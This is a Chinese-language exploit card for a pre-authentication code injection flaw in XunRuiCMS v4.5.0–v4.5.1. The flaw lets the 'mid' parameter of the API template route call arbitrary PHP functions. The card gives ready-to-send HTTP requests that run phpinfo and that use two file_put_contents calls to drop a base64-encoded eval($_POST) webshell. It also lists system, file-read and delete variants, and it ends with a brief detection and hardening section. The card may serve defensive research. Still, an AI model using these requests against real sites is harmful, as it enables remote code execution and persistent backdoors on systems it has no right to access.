---
id: web-php-rce-xunruicms-api-template-function-call-injection
title: 迅睿CMS v4.5.0-v4.5.1 前台模板函数调用注入：mid 传 action=function 任意调用 file_put_contents/phpinfo
type: scenario
domain: web
path: web/php/rce
technique: xunruicms-api-template-function-call-injection
aliases:
- 迅睿CMS 前台代码注入
- XunRuiCMS api template RCE
- api_related.html mid 注入
- action=function name=file_put_contents
- param0=-1 phpinfo
- 迅睿CMS 前台 getshell
tags:
- php
- xunruicms
- cms
- rce
- code-injection
- template-injection
- file-write
- webshell
cve: []
severity: high
confidence: medium
status: verified
affected_versions: v4.5.0 - v4.5.1
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V817
  verified_at: '2026-11-15T14:16:33+08:00'
  notes: 已对照原文与截图核对：mid 参数 action=function name=file_put_contents 两步写 < 再 FILE_APPEND（<?= 与 ?php%0d 两变体）、phpinfo param0=-1、写入 webshell2.php 后生成 webshell.php、响应 {code:1,"msg":"\r\n\r\n"} 均与原文逐字符一致(img17-29)；原文明确写 v4.5.0到v4.5.1，已设 affected_versions=v4.5.0 - v4.5.1（核对通过）；原文将根因引向他文，卡片 confidence=medium 并注明需按版本源码确认，恰当。dedup 除自比对均 related/new，dup-scan 无涉及 pair。未复跑
---

## 一句话结论

迅睿CMS v4.5.0 到 v4.5.1 的前台 `index.php?s=api&c=api&m=template&...` 接口把 `mid` 参数当作模板指令解析执行；在 `mid` 里构造 `action=function name=<PHP函数> param0=<参数>...`，即可在无需后台权限的情况下调用任意 PHP 函数，例如用 `file_put_contents` 两次写入拼接出 `<?php ... ?>` 的 webshell，或用 `name=phpinfo param0=-1` 直接执行无参函数。

## 原理

- 该接口属于 API 的模板模块：请求参数 `mid` 的值会被解析成模板动作指令（`action=function name=... param0=... param1=... param2=...`），由模板引擎在服务端求值。攻击者可控 `name`（函数名）与 `param*`（参数），等价于任意 PHP 函数调用；返回值以 JSON `{"code":1,"msg":"..."}` 形式回显。
- 写文件链：`name=file_put_contents param0=webshell2.php param1=<内容>`。因为直接发送 `<?` 会被 URL 层转义/拦截，文章把写入拆成两步：第一步 `param1=<` 写入一个 `<`；第二步用 `param2=FILE_APPEND` 追加 `?` 之后的内容。访问 `webshell2.php` 时其 PHP 代码执行，从而再写出真正的 `webshell.php`。
- 两种拼接变体：`<?=` 短标签（第一步 `<`，第二步追加 `?='';file_put_contents('webshell.php',base64_decode('<base64 shell>'));`）与 `<?php` 长标签（第二步追加 `?php%0dfile_put_contents(...)`，用 `%0d` 作为开标签后的空白分隔），均以 `FILE_APPEND` 追加。
- 无参函数变体：`param0=-1` 作为「没有参数」的哨兵，例如 `action=function name=phpinfo param0=-1`；phpinfo 输出不在正常 HTML 标记内，页面不显示但可在响应源码中找到，证明代码执行。
- 约束：`mid` 需要 URL 编码（空格为 `%20`）；写文件的 `param0` 路径相对 Web 根/当前工作目录（文章写入 Web 根，可访问）。该文引用另一篇研究作为根因细节，本文只给出可复现行为，具体模板解析实现需按目标版本代码确认，故置信度 medium。

## 触发条件

- 迅睿CMS 版本 v4.5.0 ~ v4.5.1。
- 目标暴露前台 `index.php?s=api&c=api&m=template` 路由（默认存在）。
- 无需后台登录（前台接口）；Web 进程对目标目录可写。
- 目标允许 `file_put_contents` 等函数（未禁用），且写入目录 Web 可访问。

## 利用步骤

1. 验证函数执行：请求
   `/index.php?s=api&c=api&m=template&app=admin&name=api_related.html&phpcmf_dir=admin&mid=%20action=function%20name=phpinfo%20param0=-1`
   在响应源码中搜索 `disable_functions` 等 phpinfo 输出，确认代码执行。
2. 写 `<?=` 变体：先请求 `mid=%20action=function%20name=file_put_contents%20param0=webshell2.php%20param1=<` 写入 `<`；再请求 `...param0=webshell2.php%20param1=?='';file_put_contents('webshell.php',base64_decode('PD9waHAgQGV2YWwoJF9QT1NUWyd3ZWJzaGVsbCddKTs/Pg=='));%20param2=FILE_APPEND` 追加其余内容。
3. 或写 `<?php` 变体：第一步同上写 `<`；第二步 `param1=?php%0dfile_put_contents('webshell.php',base64_decode('PD9waHAgQGV2YWwoJF9QT1NUWyd3ZWJzaGVsbCddKTs/Pg=='));%20param2=FILE_APPEND`。
4. 访问 `webshell2.php`，其执行时会生成 `webshell.php`（内容为 `<?php @eval($_POST['webshell']);?>`）。
5. 访问/连接 `webshell.php`，确认命令执行。

## PoC

```http
GET /index.php?s=api&c=api&m=template&app=admin&name=api_related.html&phpcmf_dir=admin&mid=%20action=function%20name=phpinfo%20param0=-1 HTTP/1.1
Host: target
```

```http
# 第一步：写入 "<"
GET /index.php?s=api&c=api&m=template&app=admin&name=api_related.html&phpcmf_dir=admin&mid=%20action=function%20name=file_put_contents%20param0=webshell2.php%20param1=< HTTP/1.1

# 第二步：FILE_APPEND 追加 "?='';file_put_contents(...)"，访问 webshell2.php 后生成 webshell.php
GET /index.php?s=api&c=api&m=template&app=admin&name=api_related.html&phpcmf_dir=admin&mid=%20action=function%20name=file_put_contents%20param0=webshell2.php%20param1=?='';file_put_contents('webshell.php',base64_decode('PD9waHAgQGV2YWwoJF9QT1NUWyd3ZWJzaGVsbCddKTs/Pg=='));%20param2=FILE_APPEND HTTP/1.1
```

响应形如 `{"code":1,"msg":"\r\n\r\n"}`；文件内容与访问效果见文中截图（webshell2.php 为 `<?='';file_put_contents(...)` 或 `<?php` 变体）。未在本机复跑。

## 变体与关联

- 任意函数调用变体：`name=system/shell_exec`（有回显函数可直接把命令输出拼进 JSON 响应）、`name=file_get_contents` 读文件、`name=unlink` 删文件；无参函数统一 `param0=-1`。
- 同类「模板/标签参数注入导致任意代码执行」见 [[web-php-rce-foxcms-taglib-id-code-injection]]（FoxCMS 标签 id 拼入编译模板）、[[web-generic-ssti-maccms-ifex-template-tag-eval-injection]]（苹果CMS ifex 标签 @eval）；本卡是迅睿 API template 的 function 动作调用，参数与入口不同。
- 关联同 CMS 的后台 Cron 注入 [[web-php-rce-xunruicms-cron-config-write-include-rce]]（需后台权限）与前台 PHAR 反序列化 [[web-php-deserialization-xunruicms-qrcode-getimagesize-phar-ci4-system]]。

## 检测与防御

- 修复：模板指令只允许白名单内的函数与参数（或禁用 `mid` 中的 function action 用户输入），不要用用户输入决定函数名/参数；升级版本。
- 检测：访问日志中出现 `mid=` 内含 `action=function`、`name=file_put_contents`、`name=phpinfo`、`param0=-1` 等特征；Web 根目录新增 `webshell2.php`/`webshell.php` 等小文件；响应 JSON 中含命令/phpinfo 输出。
- 加固：`disable_functions` 禁用 `file_put_contents` 等写文件函数（按业务评估）、缓存/上传目录禁止脚本执行、必要时在 WAF 拦截 `mid` 参数中的 `action=function` 指令。
